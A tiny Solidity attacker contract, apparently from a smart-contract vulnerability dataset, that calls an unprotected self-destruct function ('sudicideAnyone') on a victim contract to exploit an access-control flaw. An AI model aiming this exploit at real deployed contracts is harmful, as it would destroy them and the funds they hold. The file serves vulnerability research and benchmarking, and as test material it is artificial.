pragma solidity ^0.4.24;
import "../dataset/access_control/simple_suicide.sol";

contract SimpleSuicideAttacker {
  function attack(address victim) public {
    SimpleSuicide(victim).sudicideAnyone();
  }
}
